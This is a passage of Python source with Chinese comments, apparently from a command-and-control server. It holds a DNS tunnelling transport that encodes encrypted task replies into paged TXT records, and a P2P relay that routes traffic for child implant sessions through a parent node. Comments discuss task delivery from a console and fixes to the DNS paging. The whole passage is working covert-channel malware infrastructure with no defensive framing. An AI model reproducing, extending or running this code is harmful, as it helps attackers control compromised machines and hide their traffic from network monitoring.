        frames = FrameReader().feed(payload)
        if not frames:
            return self._empty_reply(tid, question)
        sess.last_seen = time.time() * 1000
        # 用 sess.id 而不是查询名里的 sid：会话可能已被 rekey，
        # touch(sid) 会去摸一个不存在的旧 id，判活就白做了。
        self.server.registry.touch(sess.id)
        out = []
        for sealed in frames:
            # 先 pending 后正式通道，能解开 pending 就说明对端持有 psk，升级。
            ch = sess.pending_channel
            pt = None
            if ch is not None:
                try:
                    pt = ch.open(sealed)
                except ProtocolError:
                    pt = None
            if pt is None:
                ch = sess.channel
                if ch is None:
                    continue
                try:
                    pt = ch.open(sealed)
                except ProtocolError:
                    continue
            if ch is sess.pending_channel:
                sess.channel = ch
                sess.pending_channel = None
            try:
                env = parse_envelope(pt)
            except ProtocolError:
                continue
            out.extend(self.server.handle(sess, env))
        blob = b"".join(sess.channel.seal(r) for r in out)
        if not blob:
            return self._empty_reply(tid, question)
        return self._reply_pages(tid, question, key, blob)

    # ------------------------------------------------------------ 响应组装 --
    def _reply_pages(self, tid, question, key, blob):
        # 页数上限必须与客户端 DnsTransport._fetch_pages 的 `page < 16` 对齐。
        # 客户端最多只会来拉 16 页，服务端缓存再多也没人取，只会白占内存
        # （键是 (sid, peer_ip)，UDP 源地址可伪造，缓存本身就是攻击面）。
        max_pages = 16
        chunk = self.MAX_TXT * self.MAX_RECORDS
        pages = [blob[i:i + chunk] for i in range(0, len(blob), chunk)][:max_pages]
        if not pages:
            return self._empty_reply(tid, question)
        with self._lock:
            self._pages[key] = pages
        return self._txt_reply(tid, question, [pages[0]],
                               more=(len(pages) > 1), base_page=0)

    def _txt_reply(self, tid, question, chunks, more=False, base_page=0):
        """组装 TXT 应答。

        base_page 是这一批 chunks 的起始页码，必须写进每条 TXT 的 rdata[0]。

        原实现只写 page_i（chunks 内的下标，恒为 0），而客户端
        DnsTransport._assemble(records, page=seq) 是按「实际页码」过滤的：
        拉第 1 页时它筛 p==1 的记录，服务端却把所有记录都标成 0，
        于是第二页开始的字节全部被客户端丢弃。症状是 DNS 传输下
        任何超过 200*16=3200 字节的响应只剩前 3200 字节，FrameReader
        拿不到完整帧，任务静默丢失（不报错、不重传，控制台永久「已下发」）。
        """
        answers = []
        for page_i, ch in enumerate(chunks):
            for j in range(0, len(ch), self.MAX_TXT):
                part = ch[j:j + self.MAX_TXT]
                rdata = bytes([(base_page + page_i) & 0xFF, 1 if more else 0]) + part
                if len(rdata) > 255:
                    rdata = rdata[:255]
                answers.append(b"\xc0\x0c" +
                               struct.pack(">HHIH", 16, 1, 30, len(rdata)) + rdata)
                if len(answers) >= self.MAX_RECORDS:
                    break
        header = (tid + b"\x81\x80" + struct.pack(">HH", 1, len(answers)) +
                  b"\x00\x00\x00\x00")
        return header + question + b"".join(answers)

    def _empty_reply(self, tid, question):
        return (tid + b"\x81\x80" + struct.pack(">HH", 1, 0) +
                b"\x00\x00\x00\x00" + question)


def make_ssl_ctx(cert_path, key_path):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert_path, key_path)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    return ctx


# ------------------------------------------------------------- P2P 中继管道 --
class RelayConn:
    """把「父节点转发来的字节流」伪装成 TeamServer 认识的 conn.send_frame。

    TeamServer 通过 sess.conn.send_frame(blob) 下行；这里把 blob 封成
    MSG_RELAY(data) 交回父节点，由父节点原样写进子连接 socket。
    """

    def __init__(self, server, parent_sess, rid):
        self.server = server
        self.parent = parent_sess
        self.rid = rid
        self.closed = False

    def send_frame(self, blob: bytes):
        if self.closed:
            return
        self.server.send(self.parent, envelope(MSG_RELAY, {
            "rid": self.rid, "action": "data", "data": blob}))

    def close(self):
        if self.closed:
            return
        self.closed = True
        try:
            self.server.send(self.parent, envelope(MSG_RELAY, {
                "rid": self.rid, "action": "close"}))
        except Exception:
            pass


class RelayPipe:
    """一条 P2P 中继管道：把父节点推来的字节当成虚拟 TCP 连接处理。

    与 TcpListener._handle 的差别只有字节来源：不是 socket.read，
    而是父节点推来的 MSG_RELAY(data)。

    注册必须同步完成（在 core.handle 返回前），否则紧随其后的
    MSG_RELAY(data) 会因为 streams 里还没有回调而被丢弃。
    """

    def __init__(self, server, parent_sess, rid):
        self.server = server
        self.parent = parent_sess
        self.rid = rid
        self.buf = bytearray()
        self.fr = FrameReader()
        self.sess = None
        self.ready = False
        self.done = threading.Event()
        parent_sess.streams[rid] = self.feed

    # 父节点推来的数据
    def feed(self, blob, close):
        if close:
            self.done.set()
            return
        self.buf.extend(blob)
        if not self.ready:
            # 中继是流式的，HELLO 可能分几片到达，所以要按版本算出该等多少
            # 字节而不是写死长度。写死 83 会让 v2 载荷永远凑不满、卡在
            # 「握手未完成」；写死 67 会把 v3 的 host_uid 当成第一帧的帧头。
            if len(self.buf) < 3:
                return
            need = Handshake.hello_len_for(Handshake.peek_version(self.buf))
            if need == 0 or len(self.buf) < need:
                return
            hello = bytes(self.buf[:need])
            del self.buf[:need]
            try:
                ack, ch, build_hex, host_hex = self.server.accept_hello(hello, "p2p", "relay")
            except ProtocolError:
                self.done.set()
                return
            conn = RelayConn(self.server, self.parent, self.rid)
            sess = Session()
            sess.build_id = build_hex
            sess.ip = self.parent.ip
            sess.host_uid = host_hex
            sess.transport = "relay"
            sess.channel = ch
            sess.conn = conn
            sess.parent_id = self.parent.id
            if not self.server.registry.add(sess):
                self.done.set()
                return
            self.sess = sess
            self.ready = True
            conn.send_frame(ack)
            self.server.store.log("info", sess.id,
                                  "P2P 中继上线（父 %s）" % self.parent.id)
        sess = self.sess
        if not sess or not self.buf:
            return
        for sealed in self.fr.feed(bytes(self.buf)):
            try:
                env = parse_envelope(sess.channel.open(sealed))
            except ProtocolError:
                continue
            for r in self.server.handle(sess, env):
                sess.conn.send_frame(sess.channel.seal(r))
        self.buf.clear()

    def wait(self):
        self.done.wait(3600)
        self.parent.streams.pop(self.rid, None)
        if self.sess:
            self.server.registry.remove(self.sess.id, "relay closed")
            self.server.store.mark_dead(self.sess.id)


def serve_relay(server, parent_sess, rid):
    """同步注册管道后，在后台线程里等待管道结束。"""
    pipe = RelayPipe(server, parent_sess, rid)
    threading.Thread(target=pipe.wait, daemon=True).start()
    return pipe
